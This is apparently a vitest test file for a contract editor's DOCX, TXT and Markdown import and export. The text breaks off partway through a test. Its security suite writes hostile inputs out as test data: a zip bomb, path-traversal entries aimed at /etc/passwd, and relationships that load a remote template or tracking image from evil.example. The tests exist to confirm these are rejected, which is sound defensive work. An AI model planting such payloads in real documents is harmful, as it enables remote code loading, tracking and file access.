import { unzipSync, zipSync } from 'fflate'
import { describe, expect, it } from 'vitest'
import type { DocContent } from '../types'
import { serializeTableText, updateBlockText } from '../editor/immutableDoc'
import { toArrayBuffer, utf8Decode, utf8Encode } from './binary'
import { DOCX_MIME, MAX_IMPORT_BYTES } from './constants'
import { exportDocument, importDocument } from './files'
import { originalReviews } from './docxImport'

// 2x2 valid PNG raster image (pure embedded test fixture)
const TINY_PNG_BASE64 =
  'iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAIAAAD91JpzAAAADklEQVR4nGP8z8DAwAAABQoB/7b5pAAAAABJRU5ErkJggg=='
const TINY_PNG_DATA_URL = `data:image/png;base64,${TINY_PNG_BASE64}`

function base64ToUint8(b64: string): Uint8Array {
  const bin = atob(b64)
  const out = new Uint8Array(bin.length)
  for (let i = 0; i < bin.length; i += 1) {
    out[i] = bin.charCodeAt(i)
  }
  return out
}

interface BuildDocxFixtureOptions {
  documentBodyXml: string
  stylesXml?: string
  commentsXml?: string
  commentsExtendedXml?: string
  extraDocRelsXml?: string
  extraContentTypesXml?: string
  extraEntries?: Record<string, Uint8Array>
  includeImage?: boolean
}

function buildDocxFile(
  options: BuildDocxFixtureOptions,
  fileName = 'contract.docx',
): File {
  const entries: Record<string, Uint8Array> = {}

  const imageDefaultCt = options.includeImage
    ? '<Default Extension="png" ContentType="image/png"/>'
    : ''
  const commentsOverrideCt = options.commentsXml
    ? '<Override PartName="/word/comments.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.comments+xml"/>'
    : ''
  const commentsExtOverrideCt = options.commentsExtendedXml
    ? '<Override PartName="/word/commentsExtended.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.commentsExtended+xml"/>'
    : ''

  entries['[Content_Types].xml'] = utf8Encode(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  ${imageDefaultCt}
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
  <Override PartName="/word/styles.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.styles+xml"/>
  ${commentsOverrideCt}
  ${commentsExtOverrideCt}
  ${options.extraContentTypesXml ?? ''}
</Types>`)

  entries['_rels/.rels'] = utf8Encode(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>`)

  const imageRel = options.includeImage
    ? '<Relationship Id="rIdImg1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/image1.png"/>'
    : ''
  const commentsRel = options.commentsXml
    ? '<Relationship Id="rIdComments" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/comments" Target="comments.xml"/>'
    : ''
  const commentsExtRel = options.commentsExtendedXml
    ? '<Relationship Id="rIdCommentsEx" Type="http://schemas.microsoft.com/office/2011/relationships/commentsExtended" Target="commentsExtended.xml"/>'
    : ''

  entries['word/_rels/document.xml.rels'] = utf8Encode(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rIdStyles" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
  ${imageRel}
  ${commentsRel}
  ${commentsExtRel}
  ${options.extraDocRelsXml ?? ''}
</Relationships>`)

  entries['word/styles.xml'] = utf8Encode(
    options.stylesXml ??
      `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:styles xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:docDefaults>
    <w:rPrDefault>
      <w:rPr>
        <w:rFonts w:ascii="Calibri" w:hAnsi="Calibri" w:eastAsia="仿宋"/>
        <w:sz w:val="21"/>
      </w:rPr>
    </w:rPrDefault>
  </w:docDefaults>
  <w:style w:type="paragraph" w:default="1" w:styleId="Normal">
    <w:name w:val="Normal"/>
  </w:style>
  <w:style w:type="paragraph" w:styleId="Title">
    <w:name w:val="Title"/>
    <w:pPr><w:jc w:val="center"/></w:pPr>
    <w:rPr><w:b/><w:sz w:val="44"/></w:rPr>
  </w:style>
  <w:style w:type="paragraph" w:styleId="Heading1">
    <w:name w:val="heading 1"/>
    <w:pPr><w:outlineLvl w:val="0"/><w:spacing w:line="360" w:lineRule="auto"/></w:pPr>
    <w:rPr><w:b/><w:rFonts w:eastAsia="黑体"/><w:sz w:val="32"/></w:rPr>
  </w:style>
</w:styles>`,
  )

  entries['word/document.xml'] = utf8Encode(`<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document
  xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"
  xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"
  xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing"
  xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"
  xmlns:pic="http://schemas.openxmlformats.org/drawingml/2006/picture"
  xmlns:w14="http://schemas.microsoft.com/office/word/2010/wordml"
  xmlns:w15="http://schemas.microsoft.com/office/word/2012/wordml">
  <w:body>
    ${options.documentBodyXml}
    <w:sectPr>
      <w:pgSz w:w="16838" w:h="11906" w:orient="landscape"/>
      <w:pgMar w:top="1200" w:right="1440" w:bottom="1200" w:left="1440"/>
    </w:sectPr>
  </w:body>
</w:document>`)

  if (options.includeImage) {
    entries['word/media/image1.png'] = base64ToUint8(TINY_PNG_BASE64)
  }
  if (options.commentsXml) {
    entries['word/comments.xml'] = utf8Encode(options.commentsXml)
  }
  if (options.commentsExtendedXml) {
    entries['word/commentsExtended.xml'] = utf8Encode(options.commentsExtendedXml)
  }
  if (options.extraEntries) {
    for (const [k, v] of Object.entries(options.extraEntries)) {
      entries[k] = v
    }
  }

  const zipped = zipSync(entries, { level: 6 })
  return new File([toArrayBuffer(zipped)], fileName, { type: DOCX_MIME })
}

async function readZipEntriesFromBlob(blob: Blob): Promise<Record<string, Uint8Array>> {
  const buf = await blob.arrayBuffer()
  return unzipSync(new Uint8Array(buf))
}

describe('office/files DOCX 导入导出与排版保留', () => {
  it('preserves inline and repeated page boundaries from Markdown', async () => {
    const doc = await importDocument(new File(['A\fB\f\fC'], 'pages.md', { type: 'text/markdown' }))
    expect(doc.blocks.map(block => block.kind === 'pageBreak' ? 'break' : block.text))
      .toEqual(['A', 'break', 'B', 'break', 'break', 'C'])
  })

  it('does not duplicate annotations over equal table cells or reattach stale quotes', async () => {
    const doc: DocContent = {
      blocks: [{ id: 't', kind: 'table', cells: [['same', 'same']], text: 'same\tsame' }],
      suggestions: [],
      comments: [
        { id: 'c', blockId: 't', start: 5, end: 9, quote: 'same', text: 'right', author: 'A', replies: [], resolved: false },
        { id: 's', blockId: 't', start: 1, end: 5, quote: 'same', text: 'stale', author: 'A', replies: [], resolved: false },
      ],
    }
    const blob = exportDocument(doc, true)
    const archive = unzipSync(new Uint8Array(await blob.arrayBuffer()))
    expect(utf8Decode(archive['word/document.xml']).match(/<w:commentRangeStart/g)).toHaveLength(1)
    expect(utf8Decode(archive['word/comments.xml'])).not.toContain('stale')
  })

  it('完整保留中文标题、样式继承、段落多格式 run、行距、显式分页、内嵌图片及原始 OOXML 部件 roundtrip', async () => {
    const file = buildDocxFile({
      includeImage: true,
      extraContentTypesXml:
        '<Override PartName="/word/numbering.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.numbering+xml"/>',
      extraDocRelsXml:
        '<Relationship Id="rIdNum" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/numbering" Target="numbering.xml"/>',
      extraEntries: {
        'word/numbering.xml': utf8Encode(
          '<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:numbering xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:abstractNum w:abstractNumId="0"/></w:numbering>',
        ),
      },
      documentBodyXml: `
        <w:p>
          <w:pPr><w:pStyle w:val="Title"/></w:pPr>
          <w:r><w:t>技术服务与采购框架合同</w:t></w:r>
        </w:p>
        <w:p>
          <w:pPr><w:pStyle w:val="Heading1"/></w:pPr>
          <w:r><w:t>第一条 合作范围与交付标准</w:t></w:r>
        </w:p>
        <w:p>
          <w:pPr>
            <w:jc w:val="both"/>
            <w:spacing w:before="120" w:after="120" w:line="360" w:lineRule="auto"/>
          </w:pPr>
          <w:r>
            <w:rPr><w:b/><w:color w:val="C00000"/><w:sz w:val="24"/></w:rPr>
            <w:t>甲方：</w:t>
          </w:r>
          <w:r>
            <w:rPr><w:u w:val="single"/><w:sz w:val="24"/></w:rPr>
            <w:t>远景数智科技有限公司</w:t>
          </w:r>
          <w:r>
            <w:rPr><w:i/><w:sz w:val="24"/></w:rPr>
            <w:lastRenderedPageBreak/>
            <w:t>（以下简称“甲方”）</w:t>
          </w:r>
        </w:p>
        <w:p>
          <w:pPr>
            <w:spacing w:line="560" w:lineRule="exact"/>
          </w:pPr>
          <w:r>
            <w:rPr><w:sz w:val="32"/></w:rPr>
            <w:t>固定行距二十八磅公文段落。</w:t>
          </w:r>
        </w:p>
        <w:p>
          <w:r><w:br w:type="page"/></w:r>
        </w:p>
        <w:p>
          <w:pPr><w:jc w:val="center"/></w:pPr>
          <w:r>
            <w:drawing>
              <wp:inline>
                <wp:extent cx="1800000" cy="1800000"/>
                <wp:docPr id="1" name="印章示意" descr="合同签章示意图"/>
                <a:graphic>
                  <a:graphicData uri="http://schemas.openxmlformats.org/drawingml/2006/picture">
                    <pic:pic>
                      <pic:blipFill><a:blip r:embed="rIdImg1"/></pic:blipFill>
                    </pic:pic>
                  </a:graphicData>
                </a:graphic>
              </wp:inline>
            </w:drawing>
          </w:r>
        </w:p>
      `,
    })

    const imported = await importDocument(file)

    // originalDocx must be pure Base64 without data: prefix
    expect(imported.originalDocx).toBeDefined()
    expect(imported.originalDocx!.startsWith('data:')).toBe(false)
    expect(/^[A-Za-z0-9+/]+={0,2}$/.test(imported.originalDocx!)).toBe(true)

    expect(imported.blocks).toHaveLength(6)
    expect(imported.blocks[0]).toMatchObject({
      kind: 'title',
      text: '技术服务与采购框架合同',
      align: 'center',
      bold: true,
      fontSize: 22,
    })
    expect(imported.blocks[1]).toMatchObject({
      kind: 'heading',
      text: '第一条 合作范围与交付标准',
      bold: true,
      fontSize: 16,
      fontFamily: '黑体',
      lineHeight: 1.5,
    })
    expect(imported.blocks[2]).toMatchObject({
      kind: 'paragraph',
      text: '甲方：远景数智科技有限公司（以下简称“甲方”）',
      align: 'justify',
      lineHeight: 1.5,
      fontSize: 12,
      fontFamily: '仿宋',
    })
    expect(imported.blocks[2].color).toBeUndefined()
    expect(imported.blocks[2].runs).toHaveLength(3)
    expect(imported.blocks[2].runs![0]).toMatchObject({
      text: '甲方：',
      bold: true,
      color: '#c00000',
    })
    expect(imported.blocks[2].runs![1]).toMatchObject({
      text: '远景数智科技有限公司',
      underline: true,
    })
    expect(imported.blocks[2].runs![2]).toMatchObject({
      text: '（以下简称“甲方”）',
      italic: true,
    })

    expect(imported.blocks[3]).toMatchObject({
      kind: 'paragraph',
      text: '固定行距二十八磅公文段落。',
      fontSize: 16,
      lineHeight: 1.75,
    })
    expect(imported.blocks[4]).toMatchObject({
      kind: 'pageBreak',
      text: '',
    })
    expect(imported.blocks[5]).toMatchObject({
      kind: 'image',
      text: '合同签章示意图',
      image: TINY_PNG_DATA_URL,
      align: 'center',
    })

    const exportedBlob = exportDocument(imported, false)
    expect(exportedBlob.type).toBe(DOCX_MIME)
    const archive = await readZipEntriesFromBlob(exportedBlob)
    expect(archive['word/numbering.xml']).toBeDefined()
    const exportedDocXml = utf8Decode(archive['word/document.xml'])
    expect(exportedDocXml).toContain('w:orient="landscape"')
    expect(exportedDocXml).toContain('w:line="560"')
    expect(exportedDocXml).toContain('w:lineRule="exact"')

    const roundtripped = await importDocument(
      new File([exportedBlob], 'roundtrip.docx', { type: DOCX_MIME }),
    )
    expect(roundtripped.blocks.map((b) => ({ kind: b.kind, text: b.text }))).toEqual(
      imported.blocks.map((b) => ({ kind: b.kind, text: b.text })),
    )
    expect(roundtripped.blocks[2].runs).toEqual(imported.blocks[2].runs)
    expect(roundtripped.blocks[5].image).toBe(TINY_PNG_DATA_URL)
  })

  it('支持中文表格 roundtrip、单元格人工编辑、行列增删并保留原有表格底纹与边框属性', async () => {
    const file = buildDocxFile({
      documentBodyXml: `
        <w:tbl>
          <w:tblPr>
            <w:tblW w:w="5000" w:type="pct"/>
          </w:tblPr>
          <w:tblGrid>
            <w:gridCol w:w="3000"/>
            <w:gridCol w:w="3000"/>
            <w:gridCol w:w="3000"/>
          </w:tblGrid>
          <w:tr>
            <w:tc>
              <w:tcPr><w:shd w:val="clear" w:fill="E8EEF5"/></w:tcPr>
              <w:p><w:r><w:rPr><w:b/></w:rPr><w:t>阶段</w:t></w:r></w:p>
            </w:tc>
            <w:tc>
              <w:tcPr><w:shd w:val="clear" w:fill="E8EEF5"/></w:tcPr>
              <w:p><w:r><w:rPr><w:b/></w:rPr><w:t>交付物</w:t></w:r></w:p>
            </w:tc>
            <w:tc>
              <w:tcPr><w:shd w:val="clear" w:fill="E8EEF5"/></w:tcPr>
              <w:p><w:r><w:rPr><w:b/></w:rPr><w:t>付款金额</w:t></w:r></w:p>
            </w:tc>
          </w:tr>
          <w:tr>
            <w:tc><w:p><w:r><w:t>一期验收</w:t></w:r></w:p></w:tc>
            <w:tc>
              <w:p><w:r><w:t>需求规格说明书</w:t></w:r></w:p>
              <w:p><w:r><w:t>架构设计报告</w:t></w:r></w:p>
            </w:tc>
            <w:tc><w:p><w:r><w:t>¥120,000</w:t></w:r></w:p></w:tc>
          </w:tr>
        </w:tbl>
      `,
    })

    const doc = await importDocument(file)
    expect(doc.blocks).toHaveLength(1)
    const tableBlock = doc.blocks[0]
    expect(tableBlock.kind).toBe('table')
    expect(tableBlock.cells).toEqual([
      ['阶段', '交付物', '付款金额'],
      ['一期验收', '需求规格说明书\n架构设计报告', '¥120,000'],
    ])

    // Use the same table text projection as the editor.
    tableBlock.cells![1][2] = '¥150,000'
    tableBlock.cells!.push(['终验上线', '系统源码与运维手册', '¥200,000'])
    tableBlock.text = serializeTableText(tableBlock.cells!)

    const exported = exportDocument(doc, false)
    const archive = await readZipEntriesFromBlob(exported)
    const xml = utf8Decode(archive['word/document.xml'])
    expect(xml).toContain('E8EEF5')

    const reimported = await importDocument(
      new File([exported], 'table-edited.docx', { type: DOCX_MIME }),
    )
    expect(reimported.blocks[0].kind).toBe('table')
    expect(reimported.blocks[0].cells).toEqual([
      ['阶段', '交付物', '付款金额'],
      ['一期验收', '需求规格说明书\n架构设计报告', '¥150,000'],
      ['终验上线', '系统源码与运维手册', '¥200,000'],
    ])
  })

  it('正确处理人工修改：编辑段落文本、局部保留多 run 样式、新增标题/分页/图片/表格及删除块', async () => {
    const file = buildDocxFile({
      documentBodyXml: `
        <w:p>
          <w:r><w:rPr><w:b/></w:rPr><w:t>乙方：</w:t></w:r>
          <w:r><w:t>旧供应商有限公司</w:t></w:r>
          <w:r><w:rPr><w:i/></w:rPr><w:t>（服务方）</w:t></w:r>
        </w:p>
        <w:p>
          <w:r><w:t>待删除的临时备注段落</w:t></w:r>
        </w:p>
      `,
    })

    const doc = await importDocument(file)
    expect(doc.blocks).toHaveLength(2)

    doc.blocks = updateBlockText(doc, doc.blocks[0].id, '乙方：星河云原生技术有限公司（服务方）').blocks
    doc.blocks[0].lineHeight = 2

    // Remove second paragraph and append newly created blocks without sourceIndex
    doc.blocks.splice(1, 1)
    doc.blocks.push(
      {
        id: 'new-pb',
        kind: 'pageBreak',
        text: '',
      },
      {
        id: 'new-h',
        kind: 'heading',
        text: '第二条 服务级别协议',
        align: 'left',
      },
      {
        id: 'new-tbl',
        kind: 'table',
        text: '指标\t目标值\n可用性\t99.95%',
        cells: [
          ['指标', '目标值'],
          ['可用性', '99.95%'],
        ],
      },
      {
        id: 'new-img',
        kind: 'image',
        text: '架构拓扑图',
        image: TINY_PNG_DATA_URL,
      },
    )

    const blob = exportDocument(doc, false)
    const reimported = await importDocument(
      new File([blob], 'human-edited.docx', { type: DOCX_MIME }),
    )

    expect(reimported.blocks).toHaveLength(5)
    expect(reimported.blocks[0].text).toBe('乙方：星河云原生技术有限公司（服务方）')
    expect(reimported.blocks[0].lineHeight).toBe(2)
    expect(reimported.blocks[0].runs![0]).toMatchObject({ text: '乙方：', bold: true })
    expect(
      reimported.blocks[0].runs![reimported.blocks[0].runs!.length - 1],
    ).toMatchObject({
      text: '（服务方）',
      italic: true,
    })

    expect(reimported.blocks[1].kind).toBe('pageBreak')
    expect(reimported.blocks[2]).toMatchObject({
      kind: 'heading',
      text: '第二条 服务级别协议',
    })
    expect(reimported.blocks[3]).toMatchObject({
      kind: 'table',
      cells: [
        ['指标', '目标值'],
        ['可用性', '99.95%'],
      ],
    })
    expect(reimported.blocks[4]).toMatchObject({
      kind: 'image',
      text: '架构拓扑图',
      image: TINY_PNG_DATA_URL,
    })
  })

  it('导入原生批注与修订，并区分导出审阅版（待处理建议转原生修订+依据批注、过滤 resolved）与干净正文版', async () => {
    const file = buildDocxFile({
      commentsXml: `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:w14="http://schemas.microsoft.com/office/word/2010/wordml">
  <w:comment w:id="10" w:author="法务王工">
    <w:p w14:paraId="00000010"><w:r><w:t>请确认付款周期是否符合集团制度</w:t></w:r></w:p>
  </w:comment>
  <w:comment w:id="11" w:author="采购李经理">
    <w:p w14:paraId="00000011"><w:r><w:t>已与财务部核对无误</w:t></w:r></w:p>
  </w:comment>
  <w:comment w:id="12" w:author="历史审阅">
    <w:p w14:paraId="00000012"><w:r><w:t>这条旧批注已解决</w:t></w:r></w:p>
  </w:comment>
</w:comments>`,
      commentsExtendedXml: `<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w15:commentsEx xmlns:w15="http://schemas.microsoft.com/office/word/2012/wordml">
  <w15:commentEx w15:paraId="00000010" w15:done="0"/>
  <w15:commentEx w15:paraId="00000011" w15:paraIdParent="00000010" w15:done="0"/>
  <w15:commentEx w15:paraId="00000012" w15:done="1"/>
</w15:commentsEx>`,
      documentBodyXml: `
        <w:p>
          <w:r><w:t>甲方应于收到发票后</w:t></w:r>
          <w:commentRangeStart w:id="10"/>
          <w:commentRangeStart w:id="11"/>
          <w:r><w:t>三十个工作日</w:t></w:r>
          <w:commentRangeEnd w:id="10"/>
          <w:commentRangeEnd w:id="11"/>
          <w:r><w:commentReference w:id="10"/></w:r>
          <w:r><w:commentReference w:id="11"/></w:r>
          <w:r><w:t>内支付款项，逾期违约金为每日</w:t></w:r>
          <w:del w:id="1" w:author="对方律所"><w:r><w:delText>千分之五</w:delText></w:r></w:del>
          <w:ins w:id="2" w:author="对方律所"><w:r><w:t>万分之五</w:t></w:r></w:ins>
          <w:commentRangeStart w:id="12"/>
          <w:r><w:t>。</w:t></w:r>
          <w:commentRangeEnd w:id="12"/>
          <w:r><w:commentReference w:id="12"/></w:r>
        </w:p>
        <w:p>
          <w:r><w:t>争议管辖法院为合同签订地人民法院。</w:t></w:r>
        </w:p>
      `,
    })

    const records = originalReviews(unzipSync(new Uint8Array(await file.arrayBuffer())), 'word/document.xml')
    expect(records.map(r => r.text)).toEqual([
      '请确认付款周期是否符合集团制度 · 已与财务部核对无误',
      '删除 · 千分之五',
      '插入 · 万分之五',
      '已解决 · 这条旧批注已解决',
    ])
    expect(records.every(r => r.paragraph.endsWith('每日万分之五。'))).toBe(true)
    const doc = await importDocument(file)
    expect(doc.blocks[0].text).toBe(
      '甲方应于收到发票后三十个工作日内支付款项，逾期违约金为每日千分之五。',
    )
    expect(doc.comments).toHaveLength(2)
    const activeImportedComment = doc.comments.find((c) => !c.resolved)!
    const resolvedImportedComment = doc.comments.find((c) => c.resolved)!
    expect(activeImportedComment).toMatchObject({
      author: '法务王工',
      text: '请确认付款周期是否符合集团制度',
      quote: '三十个工作日',
      resolved: false,
      replies: ['已与财务部核对无误'],
    })
    expect(resolvedImportedComment.resolved).toBe(true)

    expect(doc.suggestions).toHaveLength(1)
    expect(doc.suggestions[0]).toMatchObject({
      quote: '千分之五',
      replacement: '万分之五',
      source: '对方律所',
      status: 'pending',
    })
    // Attach basis reason to first suggestion and add AI suggestions on paragraph 2
    doc.suggestions[0].title = '违约金上限调整'
    doc.suggestions[0].reason = '依据民法典第585条，原违约金比例偏高'
    doc.suggestions[0].level = 'high'

    const p2 = doc.blocks[1]
    const targetWord = '合同签订地'
    const startIdx = p2.text.indexOf(targetWord)
    doc.suggestions.push(
      {
        id: 's-pending-2',
        blockId: p2.id,
        start: startIdx,
        end: startIdx + targetWord.length,
        quote: targetWord,
        replacement: '甲方所在地',
        title: '管辖地优化',
        reason: '建议约定我方住所地法院管辖以降低诉讼成本',
        source: 'AI 合规助手',
        level: 'medium',
        status: 'pending',
      },
      {
        id: 's-rejected',
        blockId: p2.id,
        start: 0,
        end: 2,
        quote: '争议',
        replacement: '纠纷',
        reason: '已拒绝的建议不应输出',
        status: 'rejected',
      },
    )

    // 1. Export Reviewed Edition (reviewed = true)
    const reviewedBlob = exportDocument(doc, true)
    const reviewedZip = await readZipEntriesFromBlob(reviewedBlob)
    const reviewedDocXml = utf8Decode(reviewedZip['word/document.xml'])
    const reviewedCommentsXml = utf8Decode(reviewedZip['word/comments.xml'])

    expect(reviewedDocXml).toContain('w:delText')
    expect(reviewedDocXml).toContain('w:ins')
    expect(reviewedDocXml).toContain('甲方所在地')
    expect(reviewedDocXml).not.toContain('纠纷')
    expect(reviewedCommentsXml).toContain('请确认付款周期是否符合集团制度')
    expect(reviewedCommentsXml).toContain('依据民法典第585条，原违约金比例偏高')
    expect(reviewedCommentsXml).toContain('建议约定我方住所地法院管辖以降低诉讼成本')
    // Resolved comment MUST NOT be output
    expect(reviewedCommentsXml).not.toContain('这条旧批注已解决')

    // Re-import the reviewed DOCX and verify full roundtrip of comments + pending suggestions
    const reviewedReimported = await importDocument(
      new File([reviewedBlob], 'reviewed-out.docx', { type: DOCX_MIME }),
    )
    expect(reviewedReimported.comments).toHaveLength(1)
    expect(reviewedReimported.comments[0]).toMatchObject({
      author: '法务王工',
      quote: '三十个工作日',
      text: '请确认付款周期是否符合集团制度',
      resolved: false,
      replies: ['已与财务部核对无误'],
    })
    expect(reviewedReimported.suggestions).toHaveLength(2)
    expect(reviewedReimported.suggestions[0]).toMatchObject({
      quote: '千分之五',
      replacement: '万分之五',
      title: '违约金上限调整',
      reason: '依据民法典第585条，原违约金比例偏高',
      level: 'high',
      status: 'pending',
    })
    expect(reviewedReimported.suggestions[1]).toMatchObject({
      quote: '合同签订地',
      replacement: '甲方所在地',
      title: '管辖地优化',
      reason: '建议约定我方住所地法院管辖以降低诉讼成本',
      source: 'AI 合规助手',
      level: 'medium',
      status: 'pending',
    })

    // 2. Export Clean Final Body (reviewed = false)
    const cleanBlob = exportDocument(doc, false)
    const cleanZip = await readZipEntriesFromBlob(cleanBlob)
    const cleanDocXml = utf8Decode(cleanZip['word/document.xml'])
    expect(cleanZip['word/comments.xml']).toBeUndefined()
    expect(cleanZip['word/commentsExtended.xml']).toBeUndefined()
    expect(cleanDocXml).not.toContain('w:del')
    expect(cleanDocXml).not.toContain('w:ins')
    expect(cleanDocXml).not.toContain('w:commentRangeStart')

    const cleanReimported = await importDocument(
      new File([cleanBlob], 'clean-out.docx', { type: DOCX_MIME }),
    )
    expect(cleanReimported.comments).toEqual([])
    expect(cleanReimported.suggestions).toEqual([])
    expect(cleanReimported.blocks.map((b) => b.text)).toEqual([
      '甲方应于收到发票后三十个工作日内支付款项，逾期违约金为每日千分之五。',
      '争议管辖法院为合同签订地人民法院。',
    ])
  })

  it('支持 TXT 与 Markdown 导入并导出为标准 DOCX roundtrip', async () => {
    const txtFile = new File(
      ['保密协议第一条\n双方应对商业秘密严格保密。\f附件一 保密清单'],
      'nda.txt',
      { type: 'text/plain' },
    )
    const txtDoc = await importDocument(txtFile)
    expect(txtDoc.originalDocx).toBeUndefined()
    expect(txtDoc.blocks.map((b) => ({ kind: b.kind, text: b.text }))).toEqual([
      { kind: 'paragraph', text: '保密协议第一条' },
      { kind: 'paragraph', text: '双方应对商业秘密严格保密。' },
      { kind: 'pageBreak', text: '' },
      { kind: 'paragraph', text: '附件一 保密清单' },
    ])

    const mdContent = [
      '# 软件开发委托合同',
      '',
      '## 1. 项目概述',
      '',
      '本合同由**委托方**与*受托方*共同签署。',
      '',
      '| 模块 | 周期 |',
      '| --- | --- |',
      '| 智能审阅引擎 | 30天 |',
      '',
      '---',
      '',
      `![签章](${TINY_PNG_DATA_URL})`,
    ].join('\n')

    const mdFile = new File([mdContent], 'spec.md', { type: 'text/markdown' })
    const mdDoc = await importDocument(mdFile)
    expect(mdDoc.blocks.map((b) => b.kind)).toEqual([
      'title',
      'heading',
      'paragraph',
      'table',
      'pageBreak',
      'image',
    ])
    expect(mdDoc.blocks[3].cells).toEqual([
      ['模块', '周期'],
      ['智能审阅引擎', '30天'],
    ])

    const mdExported = exportDocument(mdDoc, false)
    const mdRoundtrip = await importDocument(
      new File([mdExported], 'from-md.docx', { type: DOCX_MIME }),
    )
    expect(mdRoundtrip.blocks.map((b) => ({ kind: b.kind, text: b.text }))).toEqual([
      { kind: 'title', text: '软件开发委托合同' },
      { kind: 'heading', text: '1. 项目概述' },
      { kind: 'paragraph', text: '本合同由委托方与受托方共同签署。' },
      { kind: 'table', text: '模块\t周期\n智能审阅引擎\t30天' },
      { kind: 'pageBreak', text: '' },
      { kind: 'image', text: '签章' },
    ])
  })

  describe('安全防护与非法输入拦截', () => {
    it('拒绝超出体积限制的导入文件', async () => {
      const oversizedBytes = new Uint8Array(MAX_IMPORT_BYTES + 1024)
      const hugeFile = new File([toArrayBuffer(oversizedBytes)], 'huge.txt', {
        type: 'text/plain',
      })
      await expect(importDocument(hugeFile)).rejects.toThrow(/体积/)
    })

    it('拒绝高膨胀率 ZIP 炸弹压缩包', async () => {
      // 600KB highly repetitive XML compresses to < 2KB (ratio > 300x > 100x limit)
      const repeatedPayload = `<w:p><w:r><w:t>${'中'.repeat(220_000)}</w:t></w:r></w:p>`
      const bombFile = buildDocxFile({ documentBodyXml: repeatedPayload }, 'bomb.docx')
      await expect(importDocument(bombFile)).rejects.toThrow(/膨胀/)
    })

    it('拒绝压缩包内任意路径穿越、绝对路径与反斜杠路径', async () => {
      const baseValid = await readZipEntriesFromBlob(
        buildDocxFile({ documentBodyXml: '<w:p><w:r><w:t>ok</w:t></w:r></w:p>' }),
      )

      for (const badPath of [
        '../outside.xml',
        'word/../../etc/passwd',
        '/etc/passwd',
        'C:/evil.xml',
        'word\\evil.xml',
      ]) {
        const tampered = zipSync({
          ...baseValid,
          [badPath]: utf8Encode('<x/>'),
        })
        const badFile = new File([toArrayBuffer(tampered)], 'traversal.docx', {
          type: DOCX_MIME,
        })
        await expect(importDocument(badFile)).rejects.toThrow()
      }
    })

    it('兼容 Word 和 python-docx 的包根属性与缩略图，同时禁止外部目标及嵌入包', async () => {
      const metadata = 'http://schemas.openxmlformats.org/package/2006/relationships/metadata/'
      const sample = (suffix: string, mode = '') => buildDocxFile({
        documentBodyXml: '<w:p><w:r><w:t>合同样例</w:t></w:r></w:p>',
        extraEntries: {
          '_rels/.rels': utf8Encode(`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
            <Relationship Id="rId1" Type="${metadata}core-properties" Target="docProps/core.xml"/>
            <Relationship Id="rId2" Type="${metadata}${suffix}" Target="docProps/thumbnail.jpeg" ${mode}/>
            <Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
          </Relationships>`),
          'docProps/core.xml': utf8Encode('<coreProperties/>'),
        },
      })
      await expect(importDocument(sample('thumbnail'))).resolves.toBeTruthy()
      await expect(importDocument(sample('thumbnail', 'TargetMode="External"'))).rejects.toThrow(/外部/)
      await expect(importDocument(sample('thumbnail/package'))).rejects.toThrow(/禁止/)
      await expect(importDocument(buildDocxFile({
        documentBodyXml: '<w:p/>',
        extraDocRelsXml: '<Relationship Id="rE" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/package" Target="payload.zip"/>',
      }))).rejects.toThrow(/禁止/)
    })

    it('拒绝关系外部源 TargetMode=External、外部链接图片、动态外部域与 XXE 实体', async () => {
      // 1. TargetMode="External"
      const externalRelFile = buildDocxFile({
        extraDocRelsXml:
          '<Relationship Id="rIdEvil" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/>',
        documentBodyXml: '<w:p><w:r><w:t>测试</w:t></w:r></w:p>',
      })
      await expect(importDocument(externalRelFile)).rejects.toThrow(/外部|禁止/)

      // 2. External hyperlink / image with TargetMode="External"
      const externalImgRelFile = buildDocxFile({
        extraDocRelsXml:
          '<Relationship Id="rIdExtImg" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="https://evil.example/track.png" TargetMode="External"/>',
        documentBodyXml: '<w:p><w:r><w:t>测试</w:t></w:r></w:p>',
      })
      await expect(importDocument(externalImgRelFile)).rejects.toThrow(/外部/)

      // 3. Linked blip r:link
      const linkedBlipFile = buildDocxFile({
        documentBodyXml:
